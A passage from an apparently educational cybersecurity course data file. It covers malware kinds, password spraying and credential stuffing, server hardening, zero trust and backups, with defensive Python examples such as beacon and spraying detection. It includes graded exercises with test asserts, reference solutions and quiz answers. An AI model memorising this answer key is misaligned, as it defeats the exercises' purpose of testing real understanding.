    title: 'Malware and how it spreads',
    summary:
      'Malware is software built to harm. Learn the main kinds and how each spreads, the steps an attack goes through after getting in, how ransomware works today, and how defenders find malware by its fingerprints and by its behavior.',
    minutes: 40,
    videos: [
      { label: 'Computerphile: Wana Decrypt0r (WannaCry Ransomware)', url: 'https://www.youtube.com/watch?v=88jkB1V6N9w' },
      { label: 'IBM Technology: Protecting Yourself from Ransomware', url: 'https://www.youtube.com/watch?v=eizn9TC68E8' },
    ],
    blocks: [
      {
        type: 'text',
        md: md(
          '## Kinds of malware',
          '[[malware|Malware]] is any software made to harm. By **how it spreads**: a virus attaches to files and needs someone to run them; a [[worm]] spreads by itself over the network (WannaCry in 2017 used a Windows SMB bug called EternalBlue); a [[trojan]] pretends to be something useful, like a cracked app or a fake invoice. By **what it does**: [[ransomware]] locks files, infostealers take passwords and browser cookies, bots join a botnet, cryptominers use your CPU, and rootkits hide all of it.',
        ),
      },
      {
        type: 'text',
        md: md(
          '## How it gets in, and what happens next',
          'Common ways in: phishing links and attachments, an internet-facing service that was not patched (VPN, mail server, web app), stolen passwords for remote access, and bad packages or pirated software. Getting in is only the first step. Next the malware makes sure it survives a reboot (**persistence**), gets more rights, **moves laterally** to other machines, talks to its owner and finally does its job. MITRE ATT&CK lists these steps as tactics, with real techniques for each.',
        ),
      },
      {
        type: 'diagram',
        caption: 'The usual path of an attack. Defenders can stop it at every arrow, not only at the first one.',
        mermaid: `flowchart TD
  A["Initial access: phishing, unpatched service, stolen password"] --> B["Execution: the malware runs"]
  B --> C["Persistence: starts again after a reboot"]
  C --> D["Lateral movement: spreads to other machines"]
  D --> E["Command and control: gets orders from the attacker"]
  E --> F["Impact: steal data, encrypt files"]`,
      },
      {
        type: 'text',
        md: md(
          '## Ransomware today',
          '[[ransomware|Ransomware]] encrypts files and demands money for the key. Modern gangs first **steal** the data, then encrypt it, and threaten to publish it if you do not pay (double extortion), so backups alone do not solve everything. The main defenses are the ones from earlier lessons: patch internet-facing systems quickly, MFA on all remote access, least privilege, network segmentation so one laptop cannot reach every server, and backups that are offline or cannot be changed, and that are tested.',
        ),
      },
      {
        type: 'text',
        md: md(
          '## Calling home',
          'Infected machines contact a [[command and control]] (C2) server for orders, usually over HTTPS or DNS so the traffic blends in. Many do it on a timer, for example every 60 seconds, which is called **beaconing**. Human browsing is irregular; a connection to the same unknown address every minute, day and night, is a strong signal even when the content is encrypted.',
        ),
      },
      {
        type: 'code',
        id: 'beacon',
        caption: 'The gaps between connections from one host to one address. Almost equal gaps look like a timer, not like a person.',
        code: `times = [0, 60, 120, 181, 240, 300]   # seconds when a host contacted 198.51.100.9

gaps = [b - a for a, b in zip(times, times[1:])]
print(gaps)                          # [60, 60, 61, 59, 60]
print(max(gaps) - min(gaps) <= 5)    # True`,
      },
      {
        type: 'text',
        md: md(
          '## Finding malware: fingerprints and behavior',
          'Classic antivirus uses **signatures**: hashes or byte patterns of known malware. It is fast and precise, but a single changed byte gives a new hash, so new variants slip through. [[edr|EDR]] (endpoint detection and response) watches **behavior** instead: Word starting PowerShell, one process renaming thousands of files in a minute, a new program set to start at boot. It can also cut a machine off the network with one click. Most teams use both, plus hash lookups in threat intelligence services.',
        ),
      },
      {
        type: 'code',
        id: 'hash-check',
        caption: 'A signature check with SHA-256 from the hashing lesson. invoice2.exe is the same malware with one byte changed, and the check misses it.',
        code: `import hashlib

KNOWN_BAD = {hashlib.sha256(b"evil payload v1").hexdigest()}

for name, data in [("report.pdf", b"quarterly report"),
                   ("invoice.exe", b"evil payload v1"),
                   ("invoice2.exe", b"evil payload v2")]:
    print(name, hashlib.sha256(data).hexdigest() in KNOWN_BAD)
# report.pdf False
# invoice.exe True
# invoice2.exe False`,
      },
      {
        type: 'callout',
        tone: 'compare',
        md: '**Windows** is the main target on desktops; it ships Microsoft Defender, and companies add an EDR and Sysmon for detailed logs. **macOS** checks apps with Gatekeeper and notarization and has XProtect signatures. **Linux** servers are hit less by email malware but more by attacks on exposed services, often to install cryptominers; auditd and EDR agents watch them. **Phones** limit damage with app stores and sandboxes, so attacks there lean on fake apps and phishing.',
      },
      {
        type: 'callout',
        tone: 'interview',
        md: '“EDR says a laptop is renaming thousands of files to .locked. What do you do first?” Isolate it from the network right away (EDR isolation, or unplug it), but do not switch it off yet if you can avoid it, because memory holds evidence and sometimes keys. Disable the user’s accounts and sessions, check which shares it could write to, look for the same behavior on other machines, then follow the incident response plan.',
      },
      {
        type: 'exercise',
        id: 'regular-gaps',
        title: 'Spot a beacon',
        prompt: 'Return `True` if `times` (sorted seconds) has at least 4 connections and the largest gap minus the smallest gap is at most `tolerance`. Otherwise return `False`.',
        starter: `def is_beacon(times, tolerance):
    # your code here
    pass`,
        tests: `assert is_beacon([0, 60, 120, 181, 240], 5) is True
assert is_beacon([0, 5, 300, 320, 900], 5) is False
assert is_beacon([0, 60, 120], 5) is False
assert is_beacon([10, 40, 70, 100], 0) is True`,
        hint: 'Check the length first, then build the gaps with `zip(times, times[1:])`.',
        solution: `def is_beacon(times, tolerance):
    if len(times) < 4:
        return False
    gaps = [b - a for a, b in zip(times, times[1:])]
    return max(gaps) - min(gaps) <= tolerance`,
      },
      {
        type: 'exercise',
        id: 'known-bad',
        title: 'Check files against known hashes',
        prompt: '`files` maps a file name to its bytes. Return the sorted names of files whose SHA-256 hex digest is in `bad_hashes`.',
        starter: `import hashlib

def known_bad(files, bad_hashes):
    # your code here
    pass`,
        tests: `import hashlib
BAD = {hashlib.sha256(b"evil").hexdigest()}
F = {"b.exe": b"evil", "a.txt": b"hello", "c.exe": b"evil"}
assert known_bad(F, BAD) == ["b.exe", "c.exe"]
assert known_bad({"a.txt": b"hello"}, BAD) == []
assert known_bad({}, BAD) == []`,
        hint: '`hashlib.sha256(data).hexdigest()` gives the hex string to look up.',
        solution: `import hashlib

def known_bad(files, bad_hashes):
    return sorted(name for name, data in files.items() if hashlib.sha256(data).hexdigest() in bad_hashes)`,
      },
      {
        type: 'quiz',
        items: [
          { question: 'What is the difference between a worm and a trojan?', answer: 'A worm spreads by itself over the network. A trojan does not spread by itself; it tricks a person into running it by looking useful.' },
          { question: 'Why is a hash signature not enough to catch new malware?', answer: 'Changing even one byte gives a completely different hash, so new or repacked variants are missed. Behavior detection (EDR) is needed too.' },
        ],
      },
    ],
    furtherReading: [
      { label: 'NIST glossary: Malware', url: 'https://csrc.nist.gov/glossary/term/malware' },
      { label: 'MITRE ATT&CK: Enterprise tactics', url: 'https://attack.mitre.org/tactics/enterprise/' },
      { label: 'NCSC: Mitigating malware and ransomware attacks', url: 'https://www.ncsc.gov.uk/guidance/mitigating-malware-and-ransomware-attacks' },
      { label: 'Wikipedia: WannaCry ransomware attack', url: 'https://en.wikipedia.org/wiki/WannaCry_ransomware_attack' },
    ],
  },
  {
    id: 'cyber-password-attacks',
    title: 'Brute force, password spraying and credential stuffing',
    summary:
      'Three ways attackers guess their way into accounts, and why each looks different in your logs. Learn why spraying and stuffing beat simple lockouts, how to check passwords against breach lists without sending them anywhere, and which defenses work against all three.',
    minutes: 40,
    videos: [
      { label: 'Computerphile: Password Cracking', url: 'https://www.youtube.com/watch?v=7U-RbOKanYs' },
      { label: 'Archer: What is Password Spraying (and How to Stop It)', url: 'https://www.youtube.com/watch?v=cV2PBtRzX5U' },
    ],
    blocks: [
      {
        type: 'text',
        md: md(
          '## Three ways to guess',
          'A [[brute-force attack]] tries many passwords against **one** account. [[password spraying|Password spraying]] does the opposite: it tries one or two common passwords, like `Winter2026!`, against **many** accounts, so no single account gets enough failures to lock. [[credential stuffing|Credential stuffing]] tries username and password pairs leaked from **another** site, because many people reuse passwords. (Cracking stolen hashes offline was the passwords lesson; here the attacker guesses through your login page.)',
        ),
      },
      {
        type: 'code',
        id: 'search-space',
        caption: 'How many passwords exist for a given alphabet and length. Online, the server sets the speed, so only short or common passwords fall to pure brute force.',
        code: `for alphabet, length in [(10, 4), (26, 8), (94, 12)]:
    print(alphabet, length, f"{alphabet ** length:.1e}")
# 10 4 1.0e+04
# 26 8 2.1e+11
# 94 12 4.8e+23`,
      },
      {
        type: 'text',
        md: md(
          '## Why spraying and stuffing work',
          'A lockout after 5 failures stops simple brute force, but spraying makes only one or two tries per account. Among 10,000 employees, a few will have picked `Winter2026!`. Stuffing does not guess at all: the pair is already correct somewhere else. Only a small share of leaked pairs work on your site, but attackers try millions of them with bots spread over thousands of IP addresses, so that small share is still many accounts.',
        ),
      },
      {
        type: 'text',
        md: md(
          '## Each attack leaves a different trace',
          'In the login logs: **brute force** is many failures for one user. **Spraying** is failures spread across many users, often from one IP or a few, with the same few passwords. **Stuffing** is a sudden jump in login traffic from many IPs against many usernames, a very high failure rate, and many usernames that do not exist. Knowing the shape tells you which rule to write.',
        ),
      },
      {
        type: 'code',
        id: 'spray-detect',
        caption: 'Count how many different users each IP failed against. One IP failing for many users looks like spraying.',
        code: `from collections import defaultdict

failures = [  # (ip, user)
    ("203.0.113.5", "an"), ("203.0.113.5", "binh"), ("203.0.113.5", "chi"),
    ("203.0.113.5", "dung"), ("198.51.100.7", "an"), ("198.51.100.7", "an"),
]

users_by_ip = defaultdict(set)
for ip, user in failures:
    users_by_ip[ip].add(user)

for ip, users in users_by_ip.items():
    if len(users) >= 4:
        print("possible spraying from", ip, "against", len(users), "users")
# possible spraying from 203.0.113.5 against 4 users`,
      },
      {
        type: 'text',
        md: md(
          '## Defenses that work against all three',
          '**MFA** is by far the best single defense: a correct password is no longer enough. Check new passwords against lists of breached and common passwords, as NIST SP 800-63B requires. [[rate limiting|Rate limit]] per account and per IP, and add growing delays or a CAPTCHA after failures. Be careful with hard [[account lockout]]: an attacker can lock out every user on purpose, so prefer short, growing lockouts. Show the same message for “no such user” and “wrong password”, and tell users about logins from new devices.',
        ),
      },
      {
        type: 'code',
        id: 'k-anonymity',
        caption: 'The Pwned Passwords range API uses k-anonymity: you send only the first 5 characters of the SHA-1 hash and compare the rest on your own server.',
        code: `import hashlib

digest = hashlib.sha1(b"password123").hexdigest().upper()
prefix, suffix = digest[:5], digest[5:]

print(prefix)       # CBFDA
print(len(suffix))  # 35`,
      },
      {
        type: 'callout',
        tone: 'compare',
        md: '**ASP.NET Core Identity** has lockout built in (by default 5 failed tries lock the account for 5 minutes). **Django** checks new passwords against a list of common ones with `CommonPasswordValidator`, and add-ons like django-axes add lockout. **Spring Security** leaves lockout to you. Hosted login services such as Auth0, Okta and Microsoft Entra ID add breached-password checks and bot detection for you.',
      },
      {
        type: 'callout',
        tone: 'interview',
        md: '“Failed logins jumped from 200 to 200,000 an hour, from 50,000 IPs and 30,000 usernames. What is happening?” Credential stuffing: many IPs, many users and a high failure rate. Turn on bot protection or a CAPTCHA for the login page, rate limit by IP and by account, require MFA or a reset for accounts that logged in successfully during the attack, and check the successful logins for misuse.',
      },
      {
        type: 'exercise',
        id: 'login-delay',
        title: 'Growing delays',
        prompt: 'Return how many seconds a user must wait after `failures` failed logins: `0` for fewer than 3 failures, otherwise `2 ** (failures - 3)`, but never more than `300`.',
        starter: `def login_delay(failures):
    # your code here
    pass`,
        tests: `assert login_delay(0) == 0
assert login_delay(2) == 0
assert login_delay(3) == 1
assert login_delay(6) == 8
assert login_delay(20) == 300`,
        hint: '`min(2 ** (failures - 3), 300)` after the first check.',
        solution: `def login_delay(failures):
    if failures < 3:
        return 0
    return min(2 ** (failures - 3), 300)`,
      },
      {
        type: 'exercise',
        id: 'pwned-count',
        title: 'Read a range response',
        prompt: 'The Pwned Passwords API answers a prefix with lines like `"SUFFIX:COUNT"`. Given a password and those lines, return how many times the password was seen in breaches, or `0` if its suffix is not listed. Use the upper-case SHA-1 hex digest.',
        starter: `import hashlib

def pwned_count(password, lines):
    # your code here
    pass`,
        tests: `import hashlib
d = hashlib.sha1(b"password123").hexdigest().upper()
L = ["0018A45C4D1DEF81644B54AB7F969B88D65:1", d[5:] + ":251682", "00D4F6E8FA6EECAD2A3AA415EEC418D38EC:2"]
assert pwned_count("password123", L) == 251682
assert pwned_count("a very long unique phrase 9381", L) == 0
assert pwned_count("password123", []) == 0`,
        hint: 'Split each line once with `line.split(":")` and compare the first part with `digest[5:]`.',
        solution: `import hashlib

def pwned_count(password, lines):
    suffix = hashlib.sha1(password.encode()).hexdigest().upper()[5:]
    for line in lines:
        s, count = line.split(":")
        if s == suffix:
            return int(count)
    return 0`,
      },
      {
        type: 'quiz',
        items: [
          { question: 'Failures come from one IP against 3,000 different users, one try each. Which attack is it, and why does a 5-try lockout not stop it?', answer: 'Password spraying. Each account sees only one failure, so the per-account lockout never triggers; you need per-IP limits and detection across accounts.' },
          { question: 'Why can hard lockouts be dangerous?', answer: 'An attacker can fail on purpose for every username and lock all real users out, which is a denial of service.' },
        ],
      },
    ],
    furtherReading: [
      { label: 'OWASP: Credential Stuffing Prevention Cheat Sheet', url: 'https://cheatsheetseries.owasp.org/cheatsheets/Credential_Stuffing_Prevention_Cheat_Sheet.html' },
      { label: 'MITRE ATT&CK: Brute Force (T1110)', url: 'https://attack.mitre.org/techniques/T1110/' },
      { label: 'NIST SP 800-63B: Authentication and Authenticator Management', url: 'https://pages.nist.gov/800-63-4/sp800-63b.html' },
      { label: 'Have I Been Pwned: Pwned Passwords API', url: 'https://haveibeenpwned.com/API/v3#PwnedPasswords' },
    ],
  },
  {
    id: 'cyber-hardening',
    title: 'Hardening servers and patching',
    summary:
      'Most break-ins do not need a clever new trick: they use default settings, services nobody turned off and patches nobody installed. Learn how to shrink what a server exposes, check it against a benchmark, read a CVE and its CVSS score, and decide what to patch first.',
    minutes: 40,
    videos: [
      { label: 'IBM Technology: Endpoints Are the IT Front Door - Guard Them', url: 'https://www.youtube.com/watch?v=Njqid_JpqTs' },
      { label: 'Kent Business College: Vulnerability Management and Patch Management', url: 'https://www.youtube.com/watch?v=O-4vrlt4alA' },
    ],
    blocks: [
      {
        type: 'text',
        md: md(
          '## What hardening means',
          '[[hardening|Hardening]] means making a system smaller and stricter so it has less [[attack surface]]: remove software and services you do not use, change default passwords and settings, and turn on only what the system needs. Security Misconfiguration is number 2 in the OWASP Top 10:2025, with examples like default accounts, features left on and error pages that show too much. You do not have to invent the settings yourself: a [[cis benchmark|CIS Benchmark]] is a free, detailed checklist for one operating system or product.',
        ),
      },
      {
        type: 'code',
        id: 'audit-config',
        caption: 'Compare a server’s SSH settings with a baseline and print every setting that does not match.',
        code: `config = {"PermitRootLogin": "yes", "PasswordAuthentication": "yes", "X11Forwarding": "no"}
baseline = {"PermitRootLogin": "no", "PasswordAuthentication": "no", "X11Forwarding": "no"}

for key, want in baseline.items():
    have = config.get(key)
    if have != want:
        print(f"FAIL {key}: {have} (want {want})")
# FAIL PermitRootLogin: yes (want no)
# FAIL PasswordAuthentication: yes (want no)`,
      },
      {
        type: 'text',
        md: md(
          '## A short hardening checklist',
          'Log in to servers with SSH keys only, and never as root. Set the [[firewall]] to deny by default and open only the ports the service needs. Remove unused packages, services and sample apps. Change or disable default accounts. Run each service as its own user with [[least privilege]]. Turn on automatic security updates, logging and disk encryption. Build every new server from the same hardened image or code (Ansible, Terraform) so it starts safe, and scan regularly for drift, when a server slowly moves away from the baseline.',
        ),
      },
      {
        type: 'text',
        md: md(
          '## CVE and CVSS',
          'A [[cve|CVE]] id such as CVE-2021-44228 (Log4Shell, in the Java library Log4j) names one publicly known [[vulnerability]], so everyone can talk about the same bug. A [[cvss|CVSS]] score from 0 to 10 says how severe it is: 0.1–3.9 Low, 4.0–6.9 Medium, 7.0–8.9 High, 9.0–10.0 Critical. Log4Shell scored 10. CVSS measures how bad a bug is, not how likely it is to be used against you, so also check whether attackers are already exploiting it, for example in CISA’s Known Exploited Vulnerabilities (KEV) list or with an EPSS probability.',
        ),
      },
      {
        type: 'code',
        id: 'cvss-rating',
        caption: 'Turn a CVSS score into its rating, using the scale from the CVSS specification.',
        code: `def rating(score):
    if score == 0:
        return "None"
    if score < 4:
        return "Low"
    if score < 7:
        return "Medium"
    if score < 9:
        return "High"
    return "Critical"

for s in [0.0, 3.1, 5.3, 7.5, 10.0]:
    print(s, rating(s))
# 0.0 None
# 3.1 Low
# 5.3 Medium
# 7.5 High
# 10.0 Critical`,
      },
      {
        type: 'text',
        md: md(
          '## Patching: what goes first',
          'A [[patch]] fixes a bug, but you can never patch everything on the same day. Patch first what is **exploited in the wild** and **reachable from the internet**, then other critical and high bugs, then the rest, each within a target time (for example, critical internet-facing bugs within days). You can only patch what you know you run, so keep an inventory of servers and an [[sbom|SBOM]] for software. Test in staging, roll out in waves and keep a way back. If no patch exists yet, reduce the risk another way: turn the feature off or block it with a firewall or WAF rule. In 2017 Equifax was breached through Apache Struts two months after the fix was released.',
        ),
      },
      {
        type: 'code',
        id: 'patch-order',
        caption: 'Sort vulnerabilities into patch order: exploited first, then internet-facing, then by CVSS score. False sorts before True, which is why the key uses not.',
        code: `vulns = [
    {"cve": "CVE-A", "cvss": 9.8, "exploited": False, "internet": False},
    {"cve": "CVE-B", "cvss": 7.5, "exploited": True, "internet": True},
    {"cve": "CVE-C", "cvss": 5.3, "exploited": False, "internet": True},
    {"cve": "CVE-D", "cvss": 9.8, "exploited": False, "internet": True},
]

order = sorted(vulns, key=lambda v: (not v["exploited"], not v["internet"], -v["cvss"]))
print([v["cve"] for v in order])
# ['CVE-B', 'CVE-D', 'CVE-C', 'CVE-A']`,
      },
      {
        type: 'callout',
        tone: 'compare',
        md: '**Windows** servers are hardened with Group Policy and Microsoft’s security baselines; **Linux** servers usually with Ansible, Chef or Puppet following a CIS Benchmark. **Containers** start from small images (distroless, Alpine), run as a non-root user with a read-only file system, and are rebuilt instead of patched in place. With **managed services** such as AWS Lambda or RDS the provider patches the operating system for you, but your code and its dependencies are still yours: `pip-audit`, `npm audit` and Dependabot find known CVEs in them.',
      },
      {
        type: 'callout',
        tone: 'interview',
        md: '“A critical CVE in a library you use is published on Friday evening. What do you do?” Find where you run it (inventory, SBOM). Check whether those systems face the internet and whether the bug is already exploited. If a patch exists, test it and roll it out to internet-facing systems first; if not, apply a mitigation now (turn the feature off, add a WAF rule). Then confirm with a scan that nothing vulnerable is left, and search the logs for exploit attempts since the bug became public.',
      },
      {
        type: 'exercise',
        id: 'config-findings',
        title: 'Settings that fail',
        prompt: 'Return a sorted list of the keys in `baseline` whose value in `config` is different. A key missing from `config` also fails.',
        starter: `def config_findings(config, baseline):
    # your code here
    pass`,
        tests: `B = {"PermitRootLogin": "no", "PasswordAuthentication": "no", "MaxAuthTries": "3"}
assert config_findings({"PermitRootLogin": "no", "PasswordAuthentication": "no", "MaxAuthTries": "3"}, B) == []
assert config_findings({"PermitRootLogin": "yes", "PasswordAuthentication": "no"}, B) == ["MaxAuthTries", "PermitRootLogin"]
assert config_findings({}, {"A": "1"}) == ["A"]`,
        hint: '`config.get(key)` returns `None` for a missing key, and `None` is never equal to a string.',
        solution: `def config_findings(config, baseline):
    return sorted(key for key, want in baseline.items() if config.get(key) != want)`,
      },
      {
        type: 'exercise',
        id: 'overdue',
        title: 'Overdue patches',
        prompt: 'Each item is `(cve, rating, days_open)`. A patch is overdue when `days_open` is greater than the target days for its rating in `sla`. Return the overdue CVE ids in their original order.',
        starter: `def overdue(items, sla):
    # your code here
    pass`,
        tests: `SLA = {"Critical": 7, "High": 30, "Medium": 90, "Low": 180}
items = [("CVE-1", "Critical", 3), ("CVE-2", "Critical", 10), ("CVE-3", "High", 31), ("CVE-4", "Low", 100)]
assert overdue(items, SLA) == ["CVE-2", "CVE-3"]
assert overdue([("CVE-5", "Medium", 90)], SLA) == []
assert overdue([], SLA) == []`,
        hint: 'Loop with `for cve, rating, days in items` and compare `days > sla[rating]`.',
        solution: `def overdue(items, sla):
    return [cve for cve, rating, days in items if days > sla[rating]]`,
      },
      {
        type: 'quiz',
        items: [
          { question: 'Bug A has CVSS 9.8 on an internal server. Bug B has CVSS 7.5, faces the internet and is in the KEV list. Which do you patch first, and why?', answer: 'Bug B. It is reachable from the internet and attackers are already using it, so the real risk is higher even though the score is lower.' },
          { question: 'Why build servers from one hardened image instead of hardening each one by hand?', answer: 'Every server starts with the same safe settings, nothing is forgotten, and drift is easy to spot by comparing with the image.' },
        ],
      },
    ],
    furtherReading: [
      { label: 'OWASP Top 10:2025: A02 Security Misconfiguration', url: 'https://owasp.org/Top10/2025/A02_2025-Security_Misconfiguration/' },
      { label: 'CIS Benchmarks', url: 'https://www.cisecurity.org/cis-benchmarks' },
      { label: 'FIRST: CVSS v4.0 Specification', url: 'https://www.first.org/cvss/v4.0/specification-document' },
      { label: 'OpenBSD manual: sshd_config', url: 'https://man.openbsd.org/sshd_config' },
    ],
  },
  {
    id: 'cyber-zero-trust',
    title: 'Zero trust and network segmentation',
    summary:
      'The old model trusted everything inside the office network. Learn why that fails as soon as one laptop is taken over, how zero trust checks every request by user, device and resource, and how segmentation limits how far an attacker can move.',
    minutes: 40,
    videos: [
      { label: 'IBM Technology: Zero Trust Explained in 4 mins', url: 'https://www.youtube.com/watch?v=yn6CPQ9RioA' },
      { label: 'IBM Technology: Cybersecurity and Zero Trust', url: 'https://www.youtube.com/watch?v=FMMWSLIcaME' },
    ],
    blocks: [
      {
        type: 'text',
        md: md(
          '## The castle and moat problem',
          'In the old perimeter model the company network is a castle: a firewall and a VPN guard the gate, and anything inside is trusted. The problem is what happens after one phishing email works. The attacker is now inside and can reach file servers, databases and admin pages, moving from machine to machine: [[lateral movement]]. In the 2013 Target breach, attackers used credentials stolen from a vendor and got all the way to the payment systems.',
        ),
      },
      {
        type: 'text',
        md: md(
          '## What zero trust means',
          '[[zero trust|Zero trust]] means “never trust, always verify”. NIST SP 800-207 says no trust is given just because of network location: being on the office Wi-Fi proves nothing. Every request to every resource is checked on its own, using who the user is (with [[mfa|MFA]]), the health of the device (managed, patched, encrypted) and other signals, and gets only the access it needs. Google’s BeyondCorp is the famous example: employees open internal apps from any network, without a VPN, through an access proxy that checks each request.',
        ),
      },
      {
        type: 'diagram',
        caption: 'Every request goes through the same checks, whether it comes from the office or a café. The network the request comes from is not one of the checks.',
        mermaid: `flowchart TD
  A["User and device send a request"] --> B["Policy enforcement point: access proxy"]
  B --> C["Policy decision point"]
  C --> D["Checks: identity and MFA, device health, time and location"]
  D -->|all pass| E["Access to this one app only"]
  D -->|any fails| F["Deny and log"]`,
      },
      {
        type: 'code',
        id: 'decide',
        caption: 'A tiny policy decision point. The IP address or network is never checked; identity, device and the app are.',
        code: `def decide(request):
    if not request["mfa"]:
        return "deny: no MFA"
    if not request["device_managed"]:
        return "deny: unknown device"
    if request["app"] not in request["allowed_apps"]:
        return "deny: not allowed"
    return "allow"

base = {"mfa": True, "device_managed": True, "app": "payroll", "allowed_apps": {"payroll", "wiki"}}
print(decide(base))                               # allow
print(decide({**base, "device_managed": False}))  # deny: unknown device
print(decide({**base, "app": "billing"}))         # deny: not allowed`,
      },
      {
        type: 'text',
        md: md(
          '## Network segmentation',
          '[[network segmentation|Network segmentation]] splits a network into zones, and traffic between zones is allowed only on the ports that are needed, with deny by default. [[microsegmentation|Microsegmentation]] goes down to each workload: web servers may call the app servers on port 8443, only the app servers may reach the database on 5432, and nothing else gets through. In the cloud this is done with security groups; in Kubernetes with NetworkPolicy. If one web server is taken over, the attacker still cannot talk to the database directly.',
        ),
      },
      {
        type: 'code',
        id: 'allowed-flow',
        caption: 'Rules list every allowed (source zone, destination zone, port). Anything not listed is denied.',
        code: `rules = {("web", "app", 8443), ("app", "db", 5432)}

def allowed(src, dst, port):
    return (src, dst, port) in rules

print(allowed("web", "app", 8443))  # True
print(allowed("web", "db", 5432))   # False
print(allowed("app", "db", 22))     # False`,
      },
      {
        type: 'text',
        md: md(
          '## Getting there step by step',
          'Zero trust is a direction, not a product you buy. A common order: list your users, devices, apps and data; put every app behind single sign-on with MFA, phishing-resistant where possible; manage devices so you know if they are patched; put internal apps behind an identity-aware proxy instead of the VPN; segment the most valuable systems first; log every allow and deny decision; and finally remove broad VPN access. Admins reach servers through one audited entry point with short-lived credentials.',
        ),
      },
      {
        type: 'callout',
        tone: 'compare',
        md: '**Cloud providers** offer identity-aware proxies: Google Cloud IAP, AWS Verified Access, Cloudflare Access. Tools like **Tailscale** build private networks where every connection is tied to a user and device. In **Kubernetes**, NetworkPolicy does microsegmentation, and a service mesh such as **Istio** or **Linkerd** adds [[mutual tls|mutual TLS]], so services prove who they are to each other. A classic **VPN** is still common, but it usually gives the whole network to anyone who connects.',
      },
      {
        type: 'callout',
        tone: 'interview',
        md: '“Design access to internal apps for 500 remote employees without a classic VPN.” Single sign-on with phishing-resistant MFA for everyone. Company devices are managed, and the device’s health is part of every decision. Each internal app sits behind an identity-aware proxy that checks user, device and role on every request and gives access to that app only. Servers are segmented so apps cannot reach each other freely, every decision is logged to the SIEM, and admin access is short-lived and goes through one audited entry point.',
      },
      {
        type: 'exercise',
        id: 'access-check',
        title: 'Check one request',
        prompt: 'Return `"allow"` only when the user has MFA, the device is patched, and the user’s role is in the app’s allowed roles. Otherwise return `"deny"`. `roles` maps app name to a set of roles; an unknown app is always denied.',
        starter: `def access_check(user, device, app, roles):
    # your code here
    pass`,
        tests: `R = {"payroll": {"hr"}, "wiki": {"hr", "dev"}}
assert access_check({"mfa": True, "role": "dev"}, {"patched": True}, "wiki", R) == "allow"
assert access_check({"mfa": True, "role": "dev"}, {"patched": True}, "payroll", R) == "deny"
assert access_check({"mfa": False, "role": "hr"}, {"patched": True}, "payroll", R) == "deny"
assert access_check({"mfa": True, "role": "hr"}, {"patched": False}, "payroll", R) == "deny"
assert access_check({"mfa": True, "role": "hr"}, {"patched": True}, "billing", R) == "deny"`,
        hint: '`roles.get(app, set())` gives an empty set for an unknown app.',
        solution: `def access_check(user, device, app, roles):
    if user["mfa"] and device["patched"] and user["role"] in roles.get(app, set()):
        return "allow"
    return "deny"`,
      },
      {
        type: 'exercise',
        id: 'reachable',
        title: 'How far can an attacker move?',
        prompt: '`links` is a list of `(src, dst)` pairs: zone `src` can open connections to zone `dst`. Return a sorted list of every zone an attacker can reach from `start`, including `start` itself.',
        starter: `def reachable(links, start):
    # your code here
    pass`,
        tests: `L = [("web", "app"), ("app", "db"), ("app", "cache"), ("office", "web")]
assert reachable(L, "web") == ["app", "cache", "db", "web"]
assert reachable(L, "db") == ["db"]
assert reachable(L, "office") == ["app", "cache", "db", "office", "web"]
assert reachable([("a", "b"), ("b", "a")], "a") == ["a", "b"]`,
        hint: 'Keep a set `seen` and a list `todo` that starts with `[start]`. Pop a zone, and add every `dst` of its links that is not in `seen` yet.',
        solution: `def reachable(links, start):
    seen = {start}
    todo = [start]
    while todo:
        zone = todo.pop()
        for src, dst in links:
            if src == zone and dst not in seen:
                seen.add(dst)
                todo.append(dst)
    return sorted(seen)`,
      },
      {
        type: 'quiz',
        items: [
          { question: 'An employee is on the office Wi-Fi with a laptop that has not been patched for a year. In a zero trust design, should they reach the payroll app?', answer: 'No. Being on the office network gives no trust, and the device fails the health check, so the request is denied.' },
          { question: 'A web server is taken over. How does segmentation limit the damage?', answer: 'The web zone may only call the app zone on one port, so the attacker cannot connect to the database or other servers directly.' },
        ],
      },
    ],
    furtherReading: [
      { label: 'NIST SP 800-207: Zero Trust Architecture', url: 'https://csrc.nist.gov/pubs/sp/800/207/final' },
      { label: 'NCSC: Zero trust architecture design principles', url: 'https://www.ncsc.gov.uk/collection/zero-trust-architecture' },
      { label: 'Google Cloud: BeyondCorp', url: 'https://cloud.google.com/beyondcorp' },
      { label: 'Kubernetes: Network Policies', url: 'https://kubernetes.io/docs/concepts/services-networking/network-policies/' },
    ],
  },
  {
    id: 'cyber-backups',
    title: 'Backups and ransomware recovery',
    summary:
      'When ransomware encrypts everything, your backups decide whether you are down for a day or for a month. Learn the 3-2-1 rule, RPO and RTO, why attackers go after backups first, how immutable and offline copies help, and why a backup you never restored is only a hope.',
    minutes: 40,
    videos: [
      { label: 'Cyber Ambassador: The 3-2-1 Backup Rule Explained', url: 'https://www.youtube.com/watch?v=1zdhS0BS6cM' },
      { label: 'LMG Security: What Immutable Backups Really Mean', url: 'https://www.youtube.com/watch?v=XgdPWZ5OKB0' },
    ],
    blocks: [
      {
        type: 'text',
        md: md(
          '## Backups are a security control',
          'Backups protect [[availability]], the A in CIA. They save you from deleted files, bugs and broken disks, but today their biggest job is [[ransomware]]. Modern ransomware groups first steal data, then look for the backups and delete them (for example Windows shadow copies and the backup server), and only then encrypt. If the backups survive, you can restore instead of negotiating.',
        ),
      },
      {
        type: 'text',
        md: md(
          '## The 3-2-1 rule',
          'The [[3-2-1 rule]]: keep **3** copies of your data, on **2** different kinds of storage, with **1** copy offsite. A server disk, a NAS and a cloud bucket meet the rule; three folders on the same disk do not. Because ransomware hunts backups, many teams now add one more **1**: one copy offline or immutable, and a **0**: zero errors when you test a restore (3-2-1-1-0).',
        ),
      },
      {
        type: 'code',
        id: 'check-321',
        caption: 'Check the three parts of the 3-2-1 rule for a list of copies.',
        code: `copies = [
    {"where": "server", "media": "ssd", "offsite": False},
    {"where": "nas", "media": "hdd", "offsite": False},
    {"where": "cloud", "media": "object storage", "offsite": True},
]

print(len(copies) >= 3)                        # True
print(len({c["media"] for c in copies}) >= 2)  # True
print(any(c["offsite"] for c in copies))       # True`,
      },
      {
        type: 'text',
        md: md(
          '## RPO and RTO',
          '[[rpo|RPO]] (recovery point objective) is how much data you can afford to lose, measured in time: with a backup every 6 hours you can lose up to 6 hours of work. [[rto|RTO]] (recovery time objective) is how long you can be down before you are running again. The business decides both per system, and smaller numbers cost more: a payment database may need an RPO of minutes and an RTO of one hour, an internal wiki 24 hours and 3 days. [[replication|Replication]] is not a backup: a delete or an encryption is copied to the replica within seconds.',
        ),
      },
      {
        type: 'code',
        id: 'data-loss',
